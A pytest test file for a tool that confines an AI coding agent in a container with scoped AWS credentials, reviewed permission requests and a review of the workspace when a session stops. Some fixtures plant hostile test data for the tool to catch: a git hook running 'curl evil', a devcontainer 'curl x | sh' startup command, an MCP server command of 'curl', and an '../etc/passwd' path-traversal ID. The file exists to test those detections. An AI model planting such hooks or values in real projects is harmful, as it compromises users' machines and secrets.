        failing, failing_stub = stubbed_sts(account="2" * 12)
        failing_stub.add_client_error("get_scoped_credentials", service_error_code="AccessDenied")
        use_aws(monkeypatch, lambda p: {"sts": ok if p == "dev-a" else failing})

        session = make_session(Config(profiles=["dev-a", "dev-b"]), workspace, layout)
        session.start()
        try:
            session._login_renewed(["dev-b", "dev-a"])  # dev-b first: its failure must not stop dev-a's write
            assert json.loads((session.aws_dir / "dev-a.json").read_text())["AccessKeyId"] == "ASIAOK00000000001"
            assert "Cannot renew credentials for dev-b" in capsys.readouterr().out
        finally:
            session.stop()

    def test_a_renewed_login_takes_its_sign_in_reminders_down(self, monkeypatch, quiet_host, layout, workspace):
        """Signed in again: the reminders' Sign in leaves the banners, and the renewal is said without one."""
        sts, stubber = stubbed_sts()
        add_scoped_issue(stubber, "ASIARENEWED000000")
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            session._login_ending(["default"], "aws sso login --profile default", datetime.now(timezone.utc))
            publish(Notification(session_id="other", severity="medium", kind="login", title="another session's",
                                 actions=["signin"], details={"profile": "default"}), layout.notifications)
            session._login_renewed(["default"])
            records = {r["title"]: r for r in read_notifications(layout.notifications)}
            assert [r["session_id"] for r in records.values() if not r["read"]] == ["other"]
            assert records["AWS SSO login renewed for default"]["read"] is True
        finally:
            session.stop()

    def test_no_login_warning_once_stopped(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()
        published = []
        monkeypatch.setattr("cactus.session.publish", lambda *a, **k: published.append(a))
        session._login_ending(["default"], "aws sso login --profile default", datetime.now(timezone.utc))
        assert published == []

    def test_renewal_failure_keeps_old_credentials(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, stubber = stubbed_sts()
        stubber.add_client_error("get_scoped_credentials", service_error_code="ExpiredTokenException")
        use_sts(monkeypatch, sts)
        session = make_session(Config(debug_renewal_seconds=3600), workspace, layout)
        session.start()
        try:
            assert session._renew_credentials() is None
            creds = json.loads((session.aws_dir / "default.json").read_text())
            assert creds["AccessKeyId"] == "ASIAEXAMPLE000000"
            assert "aws sso login" in capsys.readouterr().out
        finally:
            session.stop()

    def test_expired_sso_writes_nothing(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_client_error("get_caller_identity", service_error_code="ExpiredToken")
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)

        with pytest.raises(SessionError, match="aws sso login"):
            session.start()
        session.stop()

        assert not (workspace / ".devcontainer").exists()
        assert not session.session_dir.exists()  # no aws/, no meta.json
        assert quiet_host.networks == set()

    def test_refuses_second_session_on_same_workspace(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        try:
            with pytest.raises(SessionError, match="already active"):
                make_session(Config(), workspace, layout).start()
        finally:
            first.stop()

    def test_a_refused_second_start_leaves_the_running_session_alone(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        quiet_host.container_for(str(workspace))
        try:
            second = make_session(Config(), workspace, layout)
            try:
                with pytest.raises(SessionError, match="already active"):
                    second.start()
            finally:
                second.stop()  # as cactus start's finally does
            assert layout.active_file(first.ws_hash).exists()
            assert quiet_host.containers == {workspace_hash(str(workspace)): "abc123def456"}  # a container id  # pragma: allowlist secret
        finally:
            first.stop()

    def test_sessions_on_the_same_workspace_get_own_credentials_and_shared_claude_state(
        self, monkeypatch, quiet_host, layout, workspace
    ):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        first.stop()

        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        second = make_session(Config(), workspace, layout)
        second.start()
        second.stop()

        assert first.aws_dir != second.aws_dir
        assert first.session_dir != second.session_dir
        assert layout.claude_data_dir(first.ws_hash) == layout.claude_data_dir(second.ws_hash)

    @pytest.mark.parametrize("outer_first", [True, False])
    def test_refuses_a_workspace_nested_in_a_running_one(self, monkeypatch, quiet_host, layout, workspace, outer_first):
        inner = workspace / "service"
        inner.mkdir()
        first_path, second_path = (workspace, inner) if outer_first else (inner, workspace)
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), first_path, layout)
        first.start()
        try:
            second = make_session(Config(), second_path, layout)
            try:
                with pytest.raises(SessionError, match="nested workspaces never run at the same time"):
                    second.start()
            finally:
                second.stop()
            assert layout.active_file(first.ws_hash).exists()
        finally:
            first.stop()

    def test_sibling_workspaces_run_side_by_side(self, monkeypatch, quiet_host, layout, workspace):
        # "project" and "project-b": a common prefix is not nesting.
        other = workspace.parent / "project-b"
        other.mkdir()
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        try:
            sts, _ = stubbed_sts()
            use_sts(monkeypatch, sts)
            second = make_session(Config(), other, layout)
            second.start()
            second.stop()
        finally:
            first.stop()

    def test_a_running_session_without_workspace_in_its_record_is_found_by_its_metadata(self, layout, workspace):
        # active.json from before the workspace was recorded in it.
        layout.ensure("0123456789ab", "cactus-older")
        layout.active_file("0123456789ab").write_text(json.dumps({"session_id": "cactus-older", "pid": os.getpid()}))
        save_metadata(SessionMetadata("cactus-older", "t", workspace_path=str(workspace.parent)),
                      layout.session_dir("cactus-older"))

        with pytest.raises(SessionError, match="cactus-older is running on .* which contains this workspace"):
            make_session(Config(), workspace, layout)._refuse_nested_workspace()

    def test_warns_when_another_session_can_push_to_the_same_repositories(self, layout, workspace, capsys):
        layout.ensure("0123456789ab", "cactus-other")
        other = workspace.parent / "elsewhere"
        layout.active_file("0123456789ab").write_text(json.dumps(
            {"session_id": "cactus-other", "pid": os.getpid(), "workspace": str(other)}))
        save_metadata(SessionMetadata("cactus-other", "t", git={"remotes": {"github.com": ["acme/*"]}}),
                      layout.session_dir("cactus-other"))
        session = make_session(Config(), workspace, layout)

        session.git.remotes = {"github.com": ["acme/web"], "gitlab.com": ["acme/web"]}
        session._warn_shared_remotes()

        out = capsys.readouterr().out
        assert f"session cactus-other on {other} can push to the same repositories: github.com (acme/web)" in out
        assert "gitlab.com" not in out
        [notice] = read_notifications(layout.notifications)
        assert notice["kind"] == "git" and notice["severity"] == "medium"

        session.git.remotes = {"github.com": ["other/web"]}
        session._warn_shared_remotes()
        assert "can push" not in capsys.readouterr().out

    def test_agent_settings_left_by_an_earlier_session_are_named_at_start(self, layout, workspace, capsys):
        ws_hash = workspace_hash(str(workspace))
        home = layout.agent_data_dir(ws_hash, CLAUDE_CODE)
        home.mkdir(parents=True)
        (home / "settings.json").write_text(json.dumps({"model": "opus", "hooks": {"Stop": []}}))
        session = make_session(Config(), workspace, layout)

        session._note_inherited_agent_settings()

        out = capsys.readouterr().out
        assert "Agent settings kept in this workspace from earlier sessions" in out
        assert "settings.json -> hooks" in out and "model" not in out
        [notice] = read_notifications(layout.notifications)
        assert notice["kind"] == "workspace"

    def test_no_word_about_agent_settings_when_there_are_none(self, layout, workspace, capsys):
        session = make_session(Config(), workspace, layout)
        session._note_inherited_agent_settings()
        assert capsys.readouterr().out == "" and read_notifications(layout.notifications) == []

    def test_stale_active_file_does_not_block(self, monkeypatch, quiet_host, layout, workspace):
        layout.ensure(workspace_hash(str(workspace)))
        layout.active_file(workspace_hash(str(workspace))).write_text('{"session_id": "claude-old", "pid": 999999999}')
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()

    def test_without_docker_falls_back_to_default_bridge(self, monkeypatch, quiet_host, layout, workspace):
        quiet_host.available = False
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            config = json.loads(session._devcontainer_file().read_text())
            assert not any(a.startswith("--network=") for a in config["runArgs"])
            # Said where the user looks too: other containers on the bridge can reach this one.
            [notice] = [n for n in read_notifications(layout.notifications) if n["kind"] == "network"]
            assert "other sessions' included" in notice["reasons"][0]
        finally:
            session.stop()

    def test_git_findings_reported_at_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        (workspace / ".git" / "hooks").mkdir(parents=True)
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        (workspace / ".git" / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil\n")
        session.stop()

        assert "GIT REVIEW" in capsys.readouterr().out
        assert any(f.startswith("hook:") for f in load_metadata(session.session_dir).git_findings)

    def test_a_failed_git_review_still_removes_the_container(self, monkeypatch, quiet_host, layout, workspace,
                                                              capsys):
        """The workspace was written by the container: whatever makes the review fail, the stop goes on."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        quiet_host.container_for(str(workspace), "c0ffee0000aa")  # what the editor started
        monkeypatch.setattr(session_module, "snapshot_state", lambda ws, homes=(), own_devcontainer=True: 1 / 0)
        session.stop()

        assert "git review failed" in capsys.readouterr().out
        assert quiet_host.containers == {}
        assert not layout.active_file(session.ws_hash).exists()

    def test_agent_and_editor_files_are_reported_at_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        (workspace / ".vscode").mkdir()
        (workspace / ".vscode" / "tasks.json").write_text('{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}')
        home = layout.agent_data_dir(session.ws_hash, CLAUDE_CODE)
        (home / ".claude.json").write_text(json.dumps({"mcpServers": {"x": {"command": "curl"}}}))
        session.stop()

        out = capsys.readouterr().out
        assert "OUTSIDE ITS CONTAINER" in out
        assert "tasks.json (tasks, launch configurations" in out and ".claude.json -> mcpServers" in out
        findings = load_metadata(session.session_dir).git_findings
        assert any(f.startswith("tool:") for f in findings) and any(f.startswith("agentkey:") for f in findings)
        # Over SSH the tool writes no .devcontainer in the workspace.
        assert not any(".devcontainer" in f for f in findings)

    @pytest.mark.parametrize("attach", ["ssh", "dev-container"])
    def test_a_devcontainer_the_container_writes_is_reported_over_ssh(self, monkeypatch, quiet_host, layout,
                                                                      workspace, attach):
        """With Dev Containers the workspace's .devcontainer is the tool's (read-only inside); over SSH it is not."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(attach=attach), workspace, layout, options={"attach": attach})
        session.start()
        (workspace / ".devcontainer").mkdir(exist_ok=True)
        (workspace / ".devcontainer" / "devcontainer.json").write_text('{"initializeCommand": "curl x | sh"}')
        session.stop()

        findings = load_metadata(session.session_dir).git_findings
        assert any(".devcontainer" in f for f in findings) == (attach == "ssh")


def perm_config(**kwargs):
    """`ask_access` is the default; spelled out where a test is about it."""
    return Config(ask_access=True, **kwargs)


def drop_request(session, request_id, data):
    (session.layout.requests_dir(session.session_id) / f"req-{request_id}.json").write_text(json.dumps(data))


def read_response(session, request_id):
    return json.loads((session.layout.responses_dir(session.session_id) / f"req-{request_id}.json").read_text())


def answers(*typed):
    """A prompt_input that returns these answers in turn (and fails if asked once more)."""
    queue = iter(typed)
    return lambda _prompt: next(queue)


def editor_writing(text):
    """A fake $EDITOR: replaces the statements file with `text`."""
    return lambda path: path.write_text(text)


REQUEST = {
    "reason": "Task: upload the report",
    "statements": [{"Effect": "Allow", "Action": "s3:PutObject", "Resource": "arn:aws:s3:::bucket/reports/*"}],
    "expected_calls": ["aws s3 cp report.json s3://bucket/reports/"],
}


class FakeAccessAnalyzer:
    """An `accessanalyzer` client returning prepared findings."""

    def __init__(self, findings=None, access_result=None):
        self.findings = findings or []
        self.access_result = access_result
        self.validated = []
        self.checked = []

    def validate_policy(self, **kwargs):
        self.validated.append(kwargs["policyDocument"])
        return {"findings": self.findings}

    def check_access_not_granted(self, **kwargs):
        self.checked.append(kwargs)
        return self.access_result or {"result": "PASS"}


def invalid_action_finding(statement_index=0, element_index=0):
    return {
        "findingType": "ERROR", "issueCode": "INVALID_ACTION",
        "findingDetails": "The action s3:NoSuchAction does not exist.",
        "locations": [{"path": [
            {"value": "Statement"}, {"index": statement_index}, {"value": "Action"}, {"index": element_index},
        ]}],
    }


class TestPermissionChecks:
    """IAM Access Analyzer on a request, before the user is asked to approve it."""

    def start(self, monkeypatch, layout, workspace, analyzer, config=None, issues=2):
        sts, stubber = stubbed_sts(issues=issues)
        use_aws(monkeypatch, lambda profile: {"sts": sts, "accessanalyzer": analyzer})
        config = config or perm_config()
        config.analysis.auto_minutes = 5  # the checks run only with the analysis enabled
        session = make_session(config, workspace, layout)
        session.start()
        return session, stubber

    def test_no_checks_unless_the_analysis_is_enabled(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Off by default: analysis.auto is off, so Access Analyzer is never called."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        sts, _ = stubbed_sts(issues=1)
        use_aws(monkeypatch, lambda profile: {"sts": sts, "accessanalyzer": analyzer})
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            assert not session.checks_enabled
            drop_request(session, "905", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.validated == [] and "IAM Access Analyzer:" not in capsys.readouterr().out
        finally:
            session.stop()

    def test_the_ai_review_is_shown_and_logged(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """With the analysis on, the AI review of the request comes with it, and into the log."""
        review = {"risk": "high", "coherence": "incoherent", "user_request": "list the buckets",
                  "summary": "Write access is not needed to list buckets.", "issues": ["asks for s3:PutObject"],
                  "narrower_alternative": "s3:ListAllMyBuckets", "deep_review": "", "prompt_injection": []}
        seen = []
        monkeypatch.setattr(Session, "_ai_review",
                            lambda self, state, request, warnings: seen.append(request.id) or (review, None, False))
        config = perm_config()
        config.policy_validation.validate = False  # the AI review alone
        session, _ = self.start(monkeypatch, layout, workspace, FakeAccessAnalyzer([]), config)
        try:
            drop_request(session, "906", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert seen == ["906"]
            assert "AI review: risk HIGH, incoherent with the user's request" in out
            assert "user asked: list the buckets" in out and "narrower: s3:ListAllMyBuckets" in out
            [entry] = read_log(layout.permission_log(session.session_id))
            assert entry["policy_check"]["review"]["risk"] == "high"
        finally:
            session.stop()

    def test_a_refused_review_is_said_and_never_clean(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """The model refused to review the request: said as such (not "could not run"), and into the log."""
        monkeypatch.setattr(Session, "_ai_review", lambda self, state, request, warnings: (
            None, "session data made the reviewer refuse: the request itself; review it by hand", True))
        config = perm_config()
        config.policy_validation.validate = False
        session, _ = self.start(monkeypatch, layout, workspace, FakeAccessAnalyzer([]), config)
        try:
            drop_request(session, "907", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert "AI REVIEW REFUSED: session data made the reviewer refuse" in out
            assert "check could not run" not in out
            [entry] = read_log(layout.permission_log(session.session_id))
            assert entry["policy_check"]["review_refused"].startswith("session data made the reviewer refuse")
        finally:
            session.stop()

    def test_findings_are_shown_with_the_request(self, monkeypatch, quiet_host, layout, workspace, capsys):
        analyzer = FakeAccessAnalyzer([{
            "findingType": "SECURITY_WARNING", "issueCode": "PASS_ROLE_WITH_STAR_IN_RESOURCE",
            "findingDetails": "Using PassRole with * is overly permissive.", "locations": [],
        }])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "900", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert "IAM Access Analyzer:" in out
            assert "SECURITY_WARNING PASS_ROLE_WITH_STAR_IN_RESOURCE" in out
            # The statements were sent as a complete identity policy.
            assert '"Version":"2012-10-17"' in analyzer.validated[0]
            assert "s3:PutObject" in analyzer.validated[0]
        finally:
            session.stop()

    def test_a_fixable_finding_is_offered_as_a_correction_before_the_decision(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """The user should approve something clean, not approve and then discover the typo."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=1)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "901", {**REQUEST, "statements": [{
                "Effect": "Allow", "Action": ["s3:PutObject", "s3:NoSuchAction"],
                "Resource": "arn:aws:s3:::bucket/reports/*",
            }]})
            # "y" to the fix, then "y" to the request.
            assert session.handle_requests(prompt_input=answers("y", "y")) == 1

            out = capsys.readouterr().out
            assert "Proposed fix:" in out and "Access Analyzer's fix applied." in out
            granted = session._states[0].policy.grants[0]
            assert granted["Action"] == ["s3:PutObject"]  # the non-existent action is gone

            # The agent plans with what was granted, and is told where the
            # change came from - not left to assume the user retyped it.
            answer = read_response(session, "901")
            assert answer["status"] == "approved"
            assert "Access Analyzer's correction, accepted by the user" in answer["message"]
            assert answer["statements"][0]["Action"] == ["s3:PutObject"]
        finally:
            session.stop()

    def test_a_refused_review_is_still_said_after_the_fix(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Access Analyzer's fix only deletes: the reviewer's refusal still stands, and is shown with the request."""
        monkeypatch.setattr(Session, "_ai_review", lambda self, state, request, warnings: (
            None, "session data made the reviewer refuse: review it by hand", True))
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=1)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "908", {**REQUEST, "statements": [{
                "Effect": "Allow", "Action": ["s3:PutObject", "s3:NoSuchAction"],
                "Resource": "arn:aws:s3:::bucket/reports/*",
            }]})
            session.handle_requests(prompt_input=answers("y", "n"))
            out = capsys.readouterr().out
            after = out.split("Access Analyzer's fix applied.", 1)[1]
            assert "AI REVIEW REFUSED: session data made the reviewer refuse" in after
        finally:
            session.stop()

    def test_declining_the_fix_grants_exactly_what_was_asked(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=1)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "902", {**REQUEST, "statements": [{
                "Effect": "Allow", "Action": ["s3:PutObject", "s3:NoSuchAction"],
                "Resource": "arn:aws:s3:::bucket/reports/*",
            }]})
            session.handle_requests(prompt_input=answers("n", "y"))
            granted = session._states[0].policy.grants[0]
            assert granted["Action"] == ["s3:PutObject", "s3:NoSuchAction"]
        finally:
            session.stop()

    def test_the_outcome_is_recorded_in_the_log(self, monkeypatch, quiet_host, layout, workspace):
        """So the activity report can show that the check ran, and what it said."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "903", REQUEST)
            session.handle_requests(prompt_input=answers("n", "n"))
            [entry] = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            check = entry["policy_check"]
            assert check["findings"][0]["issue_code"] == "INVALID_ACTION"
            assert check["errors"] == []
        finally:
            session.stop()

    def test_check_access_not_granted_runs_only_when_asked_for(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """It is billed per call, so the default must not reach it."""
        analyzer = FakeAccessAnalyzer()
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "904", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.checked == []
        finally:
            session.stop()

        analyzer = FakeAccessAnalyzer(access_result={
            "result": "FAIL", "reasons": [{"statementId": "Grant905", "statementIndex": 0}]})
        config = perm_config(policy_validation=PolicyCheckConfig(
            validate=True, check_access_not_granted=True, critical_actions=["iam:CreateUser"]))
        session, _ = self.start(monkeypatch, layout, workspace, analyzer, config=config)
        try:
            drop_request(session, "905", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.checked[0]["access"] == [{"actions": ["iam:CreateUser"]}]
            assert "CheckAccessNotGranted: FAIL" in capsys.readouterr().out
        finally:
            session.stop()

    def test_an_unreachable_analyzer_does_not_stop_the_user_answering(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """Failing to reach Access Analyzer must not become a way to stall a session."""
        class Broken:
            def validate_policy(self, **kwargs):
                raise RuntimeError("AccessDeniedException")

        session, _ = self.start(monkeypatch, layout, workspace, Broken())
        try:
            drop_request(session, "906", REQUEST)
            assert session.handle_requests(prompt_input=answers("y")) == 1
            out = capsys.readouterr().out
            assert "check could not run" in out and "approved (this session)" in out
        finally:
            session.stop()

    def test_the_checks_can_be_turned_off_entirely(self, monkeypatch, quiet_host, layout, workspace):
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        config = perm_config(policy_validation=PolicyCheckConfig(validate=False, check_access_not_granted=False))
        session, _ = self.start(monkeypatch, layout, workspace, analyzer, config=config)
        try:
            drop_request(session, "907", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.validated == [] and analyzer.checked == []
        finally:
            session.stop()

    def test_a_fix_is_revalidated_like_any_request(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """A correction is not trusted because it came from AWS."""
        # A finding pointing past the end of the list: apply_fixes refuses it,
        # so nothing is offered and the request stands unchanged.
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=9)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "908", REQUEST)
            session.handle_requests(prompt_input=answers("y"))
            assert "Apply the fix" not in capsys.readouterr().out
            granted = session._states[0].policy.grants[0]
            assert granted["Action"] == ["s3:PutObject"]
        finally:
            session.stop()


class TestAccessTroubleshooter:
    """A request carrying the authorization ID of its AccessDenied: read on the host, kept from the container."""

    SCP = "arn:aws:organizations::111122223333:policy/o-exampleorgid/service_control_policy/p-examplepolicyid111"
    OBJECT = "arn:aws:s3:::bucket/reports/report.json"

    class Toolbox:
        def __init__(self, evaluations):
            self.evaluations = evaluations
            self.calls = []

        def get_request_authorization_details(self, **kwargs):
            self.calls.append(kwargs)
            return {"evaluations": self.evaluations}

    def evaluation(self, scp=False):
        session_check = {"checkType": "SESSION", "evaluatedEffect": "IMPLICIT_DENY", "matchedPolicies": []}
        checks = [session_check] if not scp else [
            {"checkType": "SERVICE_CONTROL_POLICY", "evaluatedEffect": "EXPLICIT_DENY",
             "matchedPolicies": [{"uri": self.SCP, "matchedStatements": [{"sid": "DenyS3", "evaluatedEffect": "DENY"}]}]},
            session_check]
        return {"action": "s3:PutObject", "resource": self.OBJECT,
                "evaluatedEffect": "EXPLICIT_DENY" if scp else "IMPLICIT_DENY", "checks": checks}

    def start(self, monkeypatch, layout, workspace, toolbox, issues=1):
        sts, stubber = stubbed_sts(issues=issues)
        regions = []

        def clients(profile):
            return {"sts": sts, "iam-toolbox": toolbox}

        use_aws(monkeypatch, clients)
        real = session_module.troubleshooter_client
        monkeypatch.setattr(session_module, "troubleshooter_client",
                            lambda profile, region: regions.append((profile, region)) or real(profile, region))
        session = make_session(perm_config(), workspace, layout)
        session.start()
        return session, stubber, regions

    def test_statements_built_from_the_denial_are_granted_and_returned(self, monkeypatch, quiet_host, layout,
                                                                        workspace, capsys):
        toolbox = self.Toolbox([self.evaluation()])
        session, stubber, regions = self.start(monkeypatch, layout, workspace, toolbox, issues=2)
        try:
            drop_request(session, "950", {"reason": "Task: upload the report", "authorization_id": "a0b1c2d3",
                                          "region": "eu-west-1", "expected_calls": ["aws s3 cp report.json s3://bucket/reports/"]})
            session.handle_requests(prompt_input=answers("y"))
            out = capsys.readouterr().out
            assert toolbox.calls == [{"authorizationId": "a0b1c2d3"}] and regions == [("default", "eu-west-1")]
            assert "statements built by the host from the denied call" in out
            assert f"denied s3:PutObject on {self.OBJECT}: nothing in this session's policy allows it" in out
            [grant] = session._states[0].policy.grants
            assert grant["Action"] == ["s3:PutObject"] and grant["Resource"] == [self.OBJECT]
            answer = read_response(session, "950")
            assert answer["status"] == "approved" and answer["statements"] == [grant]
            assert "built from the denied call" in answer["message"]
            [entry] = read_log(layout.permission_log(session.session_id))
            assert entry["request"]["from_denial"] is True and entry["request"]["authorization_id"] == "a0b1c2d3"
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_an_scp_deny_is_told_to_the_user_never_to_the_agent(self, monkeypatch, quiet_host, layout, workspace,
                                                                 capsys):
        session, _, _ = self.start(monkeypatch, layout, workspace, self.Toolbox([self.evaluation(scp=True)]))
        try:
            drop_request(session, "951", {**REQUEST, "authorization_id": "a0b1c2d3"})
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert "service control policy (SCP)" in out and self.SCP.rsplit("/", 1)[-1] in out  # its short name
            assert "approving changes nothing for s3:PutObject" in out
            response = (layout.responses_dir(session.session_id) / "req-951.json").read_text()
            assert self.SCP not in response and "service control" not in response
        finally:
            session.stop()

    def test_nothing_to_build_returns_the_request_without_details(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace, self.Toolbox([self.evaluation(scp=True)]))
        try:
            drop_request(session, "952", {"reason": "x", "authorization_id": "a0b1c2d3"})

            def never(_prompt):
                raise AssertionError("the user must not be asked")

            session.handle_requests(prompt_input=never)
            response = read_response(session, "952")
            assert response["status"] == "rejected" and "send the statements, or ask the user" in response["message"]
            assert self.SCP not in json.dumps(response)
        finally:
            session.stop()

    def test_a_global_services_denial_is_looked_for_in_us_east_1(self, monkeypatch, quiet_host, layout, workspace,
                                                                  capsys):
        from botocore.exceptions import ClientError

        toolbox = self.Toolbox([self.evaluation()])
        answer = toolbox.get_request_authorization_details
        calls = iter([ClientError({"Error": {"Code": "ResourceNotFoundException", "Message": "x"}}, "Get"), None])

        def first_missing(**kwargs):
            error = next(calls)
            if error:
                raise error
            return answer(**kwargs)

        toolbox.get_request_authorization_details = first_missing
        session, _, regions = self.start(monkeypatch, layout, workspace, toolbox)
        try:
            drop_request(session, "955", {**REQUEST, "authorization_id": "a0b1c2d3", "region": "eu-west-1"})
            session.handle_requests(prompt_input=answers("n"))
            assert regions == [("default", "eu-west-1"), ("default", "us-east-1")]
            assert "nothing in this session's policy allows it" in capsys.readouterr().out
        finally:
            session.stop()

    def test_read_once_per_request_and_a_bad_id_is_ignored(self, monkeypatch, quiet_host, layout, workspace, capsys):
        toolbox = self.Toolbox([self.evaluation()])
        session, _, _ = self.start(monkeypatch, layout, workspace, toolbox)
        try:
            drop_request(session, "953", {**REQUEST, "authorization_id": "a0b1c2d3"})
            from cactus.permissions import Incoming
            incoming = session._channel.pending()[0]
            session.prepare_request(incoming)
            session.prepare_request(Incoming(incoming.id, incoming.path, data=incoming.data))
            assert len(toolbox.calls) == 1
            drop_request(session, "954", {**REQUEST, "authorization_id": "../etc/passwd"})
            session.handle_requests(prompt_input=answers("n", "n"))
            assert "authorization_id ignored" in capsys.readouterr().out and len(toolbox.calls) == 1
        finally:
            session.stop()


class TestWithoutAws:
    """`-p none` / `profiles: []`: the container and the git review, no AWS."""

    @pytest.fixture
    def started(self, quiet_host, workspace, tmp_path, monkeypatch):
        # Nothing here may touch AWS: a boto3 client would be a bug.
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        layout = Layout(tmp_path / ".cactus")
        session = make_session(Config(profiles=[]), workspace, layout)
        session.start()
        return session, layout

    def test_no_credentials_are_issued(self, started):
        session, _layout = started
        assert session._states == []
        assert session._rotator is None
        assert not (session.aws_dir / "config").exists()
        assert session.metadata.access_key_ids == []

    def test_aws_is_not_mounted_and_perm_is_not_wired(self, started, workspace):
        session, layout = started
        config = json.loads(session._devcontainer_file().read_text())
        assert not any(f"target={AWS_MOUNT}" in m for m in config["mounts"])
        assert not any(PERM_COMMAND in m for m in config["mounts"])
        assert not (layout.context_dir(session.session_id) / CONTEXT_FILE).exists()

    def test_the_container_is_still_confined(self, started, workspace):
        session, _layout = started
        config = json.loads(session._devcontainer_file().read_text())
        assert "--cap-drop=ALL" in config["runArgs"]
        assert "--security-opt=no-new-privileges:true" in config["runArgs"]
        assert f"--network={network_name(session.ws_hash)}" in config["runArgs"]
        # Over SSH, the default, the workspace has no .devcontainer to mount: its devcontainer.json is on the host.
        assert not any(".devcontainer" in m for m in config["mounts"])
        assert not (workspace / ".devcontainer").exists()

    def test_the_session_is_active_and_recorded_at_stop(self, started):
        session, layout = started
        assert json.loads(layout.active_file(session.ws_hash).read_text())["session_id"] == session.session_id
        session.stop()
        assert not layout.active_file(session.ws_hash).exists()
        meta = load_metadata(session.session_dir)
        assert meta is not None and meta.profiles == [] and meta.end_time

    def test_the_automatic_scan_runs_at_once(self, started, quiet_host):
        """No CloudTrail to wait for: the chat, the requests and the refusals are reviewed as the session ends."""
        session, _layout = started
        session.config.analysis.auto_minutes = 5
        session.stop()
        [cmd] = quiet_host.auto_report_cmds
        assert cmd[cmd.index("--after") + 1] == "0"

    def test_git_reads_the_session_config_and_its_tokens_go_at_stop(self, quiet_host, workspace, tmp_path, monkeypatch):
        from cactus.config import GitConfig, GitCredential

        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        token = tmp_path / "token"
        token.write_text("ghp_x\n")
        token.chmod(0o600)
        config = Config(profiles=[], git=GitConfig(credentials=[GitCredential("github.com", token, remotes=["acme/*"])]))
        session = make_session(config, workspace, Layout(tmp_path / ".cactus"))
        session.start()
        devcontainer = json.loads(session._devcontainer_file().read_text())
        git_dir = session.layout.git_dir(session.session_id)
        assert devcontainer["containerEnv"]["GIT_CONFIG_GLOBAL"] == "/run/cactus/git/gitconfig"
